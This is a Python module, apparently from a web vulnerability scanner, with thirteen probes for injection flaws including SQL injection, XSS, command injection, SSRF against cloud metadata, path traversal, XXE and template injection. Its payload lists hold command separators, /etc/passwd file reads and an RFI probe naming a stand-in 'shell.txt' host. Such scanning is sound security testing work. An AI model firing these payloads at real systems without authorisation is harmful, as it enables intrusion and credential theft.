"""Injection & input-validation tools (13)."""
from __future__ import annotations

import re
import urllib.parse

from core.base import BaseTool, register
from core.http import HttpClient

# parameter probing helpers -------------------------------------------------

FORM_RE = re.compile(r"<form[^>]*>(.*?)</form>", re.S | re.I)
INPUT_RE = re.compile(r"<input[^>]*name=[\"']([\w\-\.\[\]]+)[\"']", re.I)
ACTION_RE = re.compile(r"<form[^>]*action=[\"']([^\"']*)[\"']", re.I)
METHOD_RE = re.compile(r"<form[^>]*method=[\"'](\w+)[\"']", re.I)

JUICY_ORDER = ["id", "q", "url", "redirect", "file", "path", "cmd", "host",
               "name", "search", "view", "page", "template", "include", "lang",
               "user", "email", "token", "callback", "data", "msg", "message",
               "keyword", "query"]


def probe_specs(ctx, cli, limit=20):
    """[(url, param)] pairs: homepage form fields first, then target query
    params, then params the param-fuzzer flagged as reflected."""
    specs, seen = [], set()
    r = cli.get(ctx.target)
    if r.status:
        for m in FORM_RE.finditer(r.body):
            frag = m.group(1)
            action = ACTION_RE.search(m.group(0))
            act = action.group(1) if action else ""
            url = act if act.startswith("http") else ctx.url(act or "/")
            for name in INPUT_RE.findall(frag):
                if (url, name) not in seen:
                    seen.add((url, name))
                    specs.append((url, name))
    parsed = urllib.parse.urlparse(ctx.target)
    for k, _v in urllib.parse.parse_qsl(parsed.query, keep_blank_values=True):
        if (ctx.target, k) not in seen:
            seen.add((ctx.target, k))
            specs.append((ctx.target, k))
    shared = ctx.shared.get("reflected_params") or []
    shared_url = ctx.shared.get("reflected_url") or ctx.target
    for k in list(shared) + [p for p in JUICY_ORDER if p in shared]:
        if (shared_url, k) not in seen:
            seen.add((shared_url, k))
            specs.append((shared_url, k))
    return specs[:limit]


def build_url(url, param, value):
    parsed = urllib.parse.urlparse(url)
    q = dict(urllib.parse.parse_qsl(parsed.query, keep_blank_values=True))
    q[param] = value
    return parsed._replace(query=urllib.parse.urlencode(q)).geturl()


PASSWD_RE = re.compile(r"root:[x*]?:0:0:")


# ----------------------------------------------------------------- 1
@register
class SqliError(BaseTool):
    name = "sqli-error"
    category = "injection"
    description = "Error-based SQL injection probe across all testable parameters."

    ERRORS = {
        "MySQL": [r"You have an error in your SQL syntax", r"Warning: mysqli?_",
                  r"MySQLSyntaxErrorException", r"MariaDB"],
        "PostgreSQL": [r"PostgreSQL.*ERROR", r"Warning: pg_", r"Npgsql\."],
        "MSSQL": [r"Unclosed quotation mark", r"Microsoft OLE DB Provider for SQL",
                  r"ODBC SQL Server Driver", r"com\.microsoft\.sqlserver"],
        "Oracle": [r"\bORA-\d{5}", r"oracle\.jdbc"],
        "SQLite": [r"SQLite\.Exception", r"System\.Data\.SQLite",
                   r"sqlite3\.OperationalError", r"SQLITE_ERROR"],
        "Generic": [r"SQLSTATE\[\S+\]", r"SQLException", r"SQL syntax"],
    }

    def run(self):
        cli = HttpClient(self.ctx)
        specs = probe_specs(self.ctx, cli)
        payloads = ["'", '"', "1'", "1)", "' OR '1'='1", "1 OR 1=1"]
        hits = []
        for url, param in specs:
            for pay in payloads:
                r = cli.get(build_url(url, param, pay))
                if r.status == 0:
                    continue
                matched = None
                for db, pats in self.ERRORS.items():
                    for pat in pats:
                        m = re.search(pat, r.body, re.I)
                        if m:
                            matched = (db, m.group(0))
                            break
                    if matched:
                        break
                if matched:
                    hits.append((url, param, pay, matched))
        if hits:
            for url, param, pay, (db, sig) in hits[:10]:
                self.add("high", f"SQL error disclosed on parameter '{param}'",
                         f"Payload triggered a {db} error, revealing query structure.",
                         evidence=f"payload={pay!r} signature={sig!r}",
                         url=build_url(url, param, pay))
        else:
            self.add("info", "No SQL error signatures observed",
                     f"Tested {len(specs)} parameter(s) x {len(payloads)} payloads.")


# ----------------------------------------------------------------- 2
@register
class SqliBoolean(BaseTool):
    name = "sqli-boolean"
    category = "injection"
    description = "Boolean-based blind SQLi via true/false response comparison."

    def run(self):
        cli = HttpClient(self.ctx)
        specs = probe_specs(self.ctx, cli)
        for url, param in specs:
            base = cli.get(build_url(url, param, "1"))
            if base.status == 0:
                continue
            for tru, fls in (("1 AND 1=1", "1 AND 1=2"),
                             ("1' AND '1'='1", "1' AND '1'='2")):
                rt = cli.get(build_url(url, param, tru))
                rf = cli.get(build_url(url, param, fls))
                if rt.status == 0 or rf.status == 0:
                    continue
                lt, lf, lb = len(rt.body), len(rf.body), len(base.body)
                if rt.status == rf.status == base.status \
                        and abs(lt - lb) <= max(40, lb * 0.1) \
                        and abs(lt - lf) > max(80, lb * 0.2):
                    self.add("high", f"Boolean-based blind SQLi on parameter '{param}'",
                             f"True-condition response matches baseline ({lt} bytes) "
                             f"while false-condition differs ({lf} bytes).",
                             evidence=f"true={tru!r} false={fls!r}",
                             url=build_url(url, param, tru))
                    break


# ----------------------------------------------------------------- 3
@register
class SqliTime(BaseTool):
    name = "sqli-time"
    category = "injection"
    description = "Time-based blind SQLi using SLEEP/WAITFOR/pg_sleep delays."

    def run(self):
        cli = HttpClient(self.ctx)
        specs = probe_specs(self.ctx, cli, limit=8)
        payloads = ["1' AND SLEEP(5)-- ", "1'; WAITFOR DELAY '0:0:5'-- ",
                    "1' AND (SELECT pg_sleep(5))-- ", "1 OR SLEEP(5)-- "]
        for url, param in specs:
            base = cli.get(build_url(url, param, "1"), timeout=20)
            if base.status == 0:
                continue
            for pay in payloads:
                r = cli.get(build_url(url, param, pay), timeout=20)
                if r.status and r.elapsed - max(base.elapsed, 0.1) > 4.5:
                    self.add("high", f"Time-based blind SQLi on parameter '{param}'",
                             f"Response delayed {r.elapsed - base.elapsed:.1f}s vs "
                             f"baseline {base.elapsed:.1f}s.",
                             evidence=pay, url=build_url(url, param, pay))
                    break


# ----------------------------------------------------------------- 4
@register
class XssReflected(BaseTool):
    name = "xss-reflected"
    category = "injection"
    description = "Reflected XSS probe with encoding-aware payload matching."

    PAYLOADS = [
        ('"><svg/onload=alert(1)>',
         re.compile(r'"><svg/onload=alert\(1\)>', re.I), "high"),
        ("'><script>alert(1)</script>",
         re.compile(r"'><script>alert\(1\)</script>", re.I), "high"),
        ("<img src=x onerror=alert(1)>",
         re.compile(r"<img src=x onerror=alert\(1\)>", re.I), "high"),
        ("<svg><script>alert(1)</script>",
         re.compile(r"<svg><script>alert", re.I), "high"),
        ("<script>alert(1)</script>",
         re.compile(r"<script>alert\(1\)</script>", re.I), "high"),
        ("javascript:alert(1)//",
         re.compile(r"javascript:alert\(1\)//", re.I), "medium"),
    ]

    def run(self):
        cli = HttpClient(self.ctx)
        specs = probe_specs(self.ctx, cli)
        hits = 0
        for url, param in specs:
            for pay, pat, sev in self.PAYLOADS:
                r = cli.get(build_url(url, param, pay))
                if r.status == 0:
                    continue
                if pat.search(r.body):
                    self.add(sev, f"Reflected XSS in parameter '{param}'",
                             "Payload reflected without HTML-encoding - script "
                             "execution likely in a victim's browser.",
                             evidence=pay, url=build_url(url, param, pay))
                    hits += 1
                    break
                raw = urllib.parse.unquote(pay)
                if raw in r.body:
                    self.add("medium", f"Partial reflection in parameter '{param}'",
                             "Payload echoed with some encoding - test context-specific bypasses.",
                             evidence=raw[:60], url=build_url(url, param, pay))
                    break
        if hits == 0:
            self.add("info", "No reflected XSS found",
                     f"Tested {len(specs)} parameter(s) with {len(self.PAYLOADS)} payloads.")


# ----------------------------------------------------------------- 5
@register
class XssDom(BaseTool):
    name = "xss-dom"
    category = "injection"
    description = "Static DOM-XSS heuristics: source-to-sink flows in JavaScript."

    SINK_RE = re.compile(
        r"(document\.write\s*\(|\.innerHTML\s*=|\.outerHTML\s*=|eval\s*\(|"
        r"document\.location\s*=|location\.href\s*=|window\.open\s*\()")
    SOURCE_RE = re.compile(
        r"(location\.search|location\.hash|location\.href|document\.URL|"
        r"document\.documentURI|document\.referrer|window\.name|"
        r"new URLSearchParams\(location)")

    def run(self):
        from core.base import collect_scripts
        cli = HttpClient(self.ctx)
        suspects = []
        for label, code in collect_scripts(self.ctx, cli, max_files=8):
            if self.SOURCE_RE.search(code) and self.SINK_RE.search(code):
                suspects.append(label)
        if suspects:
            self.add("medium", "Potential DOM-based XSS (source reaches sink)",
                     "JS reads URL-controlled data (location.search/hash) and writes "
                     "it to DOM/exec sinks without visible sanitisation. Verify manually.",
                     evidence="files: " + ", ".join(suspects[:5]))
        else:
            self.add("info", "No obvious DOM-XSS source/sink pairs",
                     "Checked inline scripts + up to 8 external files.")


# ----------------------------------------------------------------- 6
@register
class CmdInjection(BaseTool):
    name = "cmd-injection"
    category = "injection"
    description = "OS command injection via ; | & $() separators (uid marker)."

    PARAM_HINTS = ["cmd", "exec", "command", "host", "ip", "ping", "domain",
                   "target", "dir", "filename"]
    UID_RE = re.compile(r"uid=\d+\([A-Za-z_][\w \-]*\)")

    def run(self):
        cli = HttpClient(self.ctx)
        specs = probe_specs(self.ctx, cli, limit=14)
        specs = sorted(specs, key=lambda s: 0 if s[1] in self.PARAM_HINTS else 1)
        found = 0
        for url, param in specs[:10]:
            base = cli.get(build_url(url, param, "websent"))
            if base.status == 0 or self.UID_RE.search(base.body):
                continue
            for sep in (";id", "|id", "&&id", "$(id)", "`id`", "\nid"):
                r = cli.get(build_url(url, param, "websent" + sep))
                if r.status and self.UID_RE.search(r.body):
                    self.add("high", f"OS command injection in parameter '{param}'",
                             "Command separator executed and uid output returned in the response.",
                             evidence=sep.replace("\n", "\\n"),
                             url=build_url(url, param, "websent" + sep))
                    found += 1
                    break
        if found == 0:
            self.add("info", "No command injection detected",
                     "Tested command separators on up to 10 parameters.")


# ----------------------------------------------------------------- 7
@register
class SsrfProbe(BaseTool):
    name = "ssrf-probe"
    category = "injection"
    description = "Server-Side Request Forgery probes incl. cloud metadata + file://."

    PARAM_HINTS = ["url", "uri", "src", "source", "dest", "destination",
                   "redirect", "target", "site", "callback", "next", "path",
                   "host", "proxy", "feed", "fetch", "image", "document", "file"]

    def run(self):
        cli = HttpClient(self.ctx)
        specs = probe_specs(self.ctx, cli, limit=14)
        specs = sorted(specs, key=lambda s: 0 if s[1] in self.PARAM_HINTS else 1)
        probes = [
            ("http://169.254.169.254/latest/meta-data/",
             re.compile(r"ami-id|instance-id|iam/security-credentials", re.I),
             "critical", "cloud metadata service reachable"),
            ("file:///etc/passwd", PASSWD_RE, "high", "local file read via file://"),
            ("http://127.0.0.1:22/", re.compile(r"SSH-2\.0|OpenSSH", re.I),
             "high", "internal SSH banner reached"),
        ]
        found = 0
        for url, param in specs[:8]:
            for value, pat, sev, title in probes:
                r = cli.get(build_url(url, param, value))
                if r.status == 0:
                    continue
                if pat.search(r.body):
                    self.add(sev, f"SSRF: {title} (parameter '{param}')",
                             "Server fetched an attacker-controlled location and "
                             "returned its content/response.",
                             evidence=value, url=build_url(url, param, value))
                    found += 1
                    break
        if found == 0:
            self.add("info", "No SSRF indicators found",
                     "Metadata endpoint, file:// and internal probes did not fire.")


# ----------------------------------------------------------------- 8
@register
class LfiScanner(BaseTool):
    name = "lfi-scanner"
    category = "injection"
    description = "Local file inclusion / path traversal with Linux+Windows+PHP targets."

    PARAM_HINTS = ["file", "path", "page", "include", "tpl", "doc", "lang",
                   "view", "read", "source", "template", "module", "img",
                   "download", "document"]
    PAYLOADS = [
        ("../../../../etc/passwd", PASSWD_RE, "linux passwd"),
        ("/etc/passwd", PASSWD_RE, "linux passwd (absolute)"),
        ("....//....//....//etc/passwd", PASSWD_RE, "linux passwd (filter bypass)"),
        ("%2e%2e%2f%2e%2e%2fetc%2fpasswd", PASSWD_RE, "linux passwd (double-encoded)"),
        ("php://filter/convert.base64-encode/resource=/etc/passwd",
         re.compile(r"cm9vdDp"), "php://filter wrapper"),
        ("..\\..\\..\\..\\windows\\win.ini",
         re.compile(r"\[fonts\]|\[extensions\]"), "windows win.ini"),
    ]

    def run(self):
        cli = HttpClient(self.ctx)
        specs = probe_specs(self.ctx, cli, limit=14)
        specs = sorted(specs, key=lambda s: 0 if s[1] in self.PARAM_HINTS else 1)
        found = 0
        for url, param in specs[:10]:
            for pay, pat, label in self.PAYLOADS:
                r = cli.get(build_url(url, param, pay))
                if r.status == 0:
                    continue
                if pat.search(r.body):
                    self.add("high", f"LFI / path traversal on parameter '{param}'",
                             f"Arbitrary file read confirmed ({label}).",
                             evidence=pay, url=build_url(url, param, pay))
                    found += 1
                    break
        if found == 0:
            self.add("info", "No path traversal detected",
                     "Tested traversal payloads on up to 10 parameters.")


# ----------------------------------------------------------------- 9
@register
class RfiScanner(BaseTool):
    name = "rfi-scanner"
    category = "injection"
    description = "Remote file inclusion detection via include-error signatures."

    PARAM_HINTS = ["url", "include", "path", "file", "page", "source", "site",
                   "template", "tpl", "view"]
    ERROR_RE = re.compile(
        r"include\(\): Failed opening|failed to open stream: (HTTP|ftp)|"
        r"allow_url_include|fopen\(\): remote|include_once\(\): Failed opening", re.I)

    def run(self):
        cli = HttpClient(self.ctx)
        specs = probe_specs(self.ctx, cli, limit=14)
        specs = sorted(specs, key=lambda s: 0 if s[1] in self.PARAM_HINTS else 1)
        found = 0
        for url, param in specs[:8]:
            r = cli.get(build_url(url, param, "http://websent-rfi.example/shell.txt"))
            if r.status and self.ERROR_RE.search(r.body):
                self.add("medium", f"Remote file inclusion signature on '{param}'",
                         "The app attempted to include a remote URL - RFI leads to RCE "
                         "when allow_url_include is on.",
                         evidence=r.body[:150], url=build_url(url, param, "http://websent-rfi.example/shell.txt"))
                found += 1
        if found == 0:
            self.add("info", "No RFI signatures found",
                     "Remote include errors were not observed.")


# ----------------------------------------------------------------- 10
@register
class XxeTester(BaseTool):
    name = "xxe-tester"
    category = "injection"
    description = "XML External Entity injection on XML-accepting endpoints (file read)."

    ENDPOINTS = ["/", "/api/xml", "/xml", "/rest", "/api/v1/xml", "/import",
                 "/soap", "/service", "/api"]
    PAYLOAD = ('<?xml version="1.0"?>'
               '<!DOCTYPE websent [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
               "<websent>&xxe;</websent>")

    def run(self):
        cli = HttpClient(self.ctx)
        tested = 0
        confirmed = 0
        for ep in self.ENDPOINTS:
            url = self.ctx.url(ep)
            r = cli.post(url, data=self.PAYLOAD.encode(),
                         headers={"Content-Type": "application/xml"},
                         allow_redirects=False)
            if r.status == 0 or r.status == 404:
                continue
            tested += 1
            if PASSWD_RE.search(r.body):
                self.add("critical", f"XXE file read confirmed at {ep}",
                         "External entity resolved and /etc/passwd returned in the response.",
                         evidence=r.body[:200], url=url)
                confirmed += 1
            elif re.search(r"failed to load external entity|external entity|"
                           r"SAXParseException|not well-formed \(invalid token\)",
                           r.body, re.I):
                self.add("medium", f"XML parser active at {ep}",
                         "Parser processed DOCTYPE/entities; confirm file read with OOB.",
                         url=url)
            elif re.search(r"doctype.*(disallow|not allowed|prohib)|dtd.*forbidden",
                           r.body, re.I):
                self.add("info", f"DOCTYPE rejected at {ep}",
                         "Parser blocks DTDs - good hardening.", url=url)
        if tested == 0:
            self.add("info", "No XML-accepting endpoints found",
                     f"Probed {len(self.ENDPOINTS)} endpoints; none accepted XML.")


# ----------------------------------------------------------------- 11
@register
class SstiTester(BaseTool):
    name = "ssti-tester"
    category = "injection"
    description = "Server-side template injection (Jinja2/Twig/Freemarker/ERB)."

    PARAM_HINTS = ["name", "template", "tpl", "view", "page", "q", "search",
                   "msg", "message", "content", "body", "subject", "greeting"]
    PAYLOADS = [
        ("{{7*7}}", re.compile(r"(?<!\d)49(?!\d)"), "Jinja2/Twig", False),
        ("${7*7}", re.compile(r"(?<!\d)49(?!\d)"), "Freemarker/EL/Thymeleaf", False),
        ("<%= 7*7 %>", re.compile(r"(?<!\d)49(?!\d)"), "ERB/EJS/JSP", False),
        ("#{7*7}", re.compile(r"(?<!\d)49(?!\d)"), "Ruby/Freemarker", False),
        ("{{7*'7'}}", re.compile(r"7777777"), "Jinja2 (string-mult confirm)", True),
    ]

    def run(self):
        cli = HttpClient(self.ctx)
        specs = probe_specs(self.ctx, cli, limit=14)
        specs = sorted(specs, key=lambda s: 0 if s[1] in self.PARAM_HINTS else 1)
        found = 0
        for url, param in specs[:10]:
            base = cli.get(build_url(url, param, "websent"))
            base_has49 = bool(re.search(r"(?<!\d)49(?!\d)", base.body)) if base.status else False
            for pay, pat, engine, strong in self.PAYLOADS:
                r = cli.get(build_url(url, param, pay))
                if r.status == 0:
                    continue
                if pat.search(r.body) and (strong or not base_has49):
                    sev = "high"
                    self.add(sev, f"SSTI ({engine}) in parameter '{param}'",
                             "Template arithmetic evaluated server-side - code "
                             "execution often achievable from SSTI.",
                             evidence=f"{pay} evaluated in response",
                             url=build_url(url, param, pay))
                    found += 1
                    break
        if found == 0:
            self.add("info", "No template injection detected",
                     "Math-evaluation payloads did not fire on any parameter.")


# ----------------------------------------------------------------- 12
@register
class CrlfInjection(BaseTool):
    name = "crlf-injection"
    category = "injection"
    description = "HTTP response splitting / header injection via CRLF."

    def run(self):
        cli = HttpClient(self.ctx)
        marker = "X-WebSentry"
        found = 0
        # path-based
        r = cli.get(self.ctx.url(f"/%0d%0a{marker}: websent1"), allow_redirects=False)
        if r.status and marker.lower() in [k.lower() for k in r.headers]:
            self.add("medium", "CRLF header injection via path",
                     "Injected CRLF produced a new response header.",
                     evidence=f"/%0d%0a{marker}", url=self.ctx.url(f"/%0d%0a{marker}"))
            found += 1
        # parameter-based
        for url, param in probe_specs(self.ctx, cli, limit=6):
            r = cli.get(build_url(url, param, f"\r\n{marker}: websent1"),
                        allow_redirects=False)
            if r.status and marker.lower() in [k.lower() for k in r.headers]:
                self.add("medium", f"CRLF header injection via parameter '{param}'",
                         "Injected CRLF produced a new response header.",
                         url=build_url(url, param, f"\r\n{marker}"))
                found += 1
                break
        if found == 0:
            self.add("info", "No CRLF injection detected",
                     "Injected headers did not surface in responses.")


# ----------------------------------------------------------------- 13
@register
class OpenRedirect(BaseTool):
    name = "open-redirect"
    category = "injection"
    description = "Open redirect via 30x Location and client-side redirects."

    PARAM_HINTS = ["redirect", "url", "uri", "next", "return", "returnto",
                   "return_to", "dest", "destination", "goto", "target",
                   "callback", "continue", "link", "out", "forward", "r", "u"]
    EVIL = "websent-evil.example"
    PAYLOADS = [f"https://{EVIL}/", f"//{EVIL}", f"/\\{EVIL}"]

    def run(self):
        cli = HttpClient(self.ctx)
        specs = probe_specs(self.ctx, cli, limit=16)
        hints = [p.lower() for p in self.PARAM_HINTS]
        specs = sorted(specs, key=lambda s: 0 if s[1].lower() in hints else 1)
        found = 0
        for url, param in specs[:10]:
            for pay in self.PAYLOADS:
                r = cli.get(build_url(url, param, pay), allow_redirects=False)
                if r.status == 0:
                    continue
                loc = r.header("location")
                if 300 <= r.status < 400 and loc and self.EVIL in loc.lower():
                    self.add("high", f"Open redirect in parameter '{param}'",
                             f"Server redirects to attacker-controlled host via Location: {loc}.",
                             evidence=pay, url=build_url(url, param, pay))
                    found += 1
                    break
                if self.EVIL in r.body.lower() and \
                        re.search(r"(http-equiv=refresh|window\.location|location\.href)",
                                  r.body, re.I):
                    self.add("medium", f"Client-side open redirect via '{param}'",
                             "Attacker URL reflected in a JS/meta redirect.",
                             evidence=pay, url=build_url(url, param, pay))
                    found += 1
                    break
        if found == 0:
            self.add("info", "No open redirect found",
                     "Redirect parameters did not accept attacker hosts.")
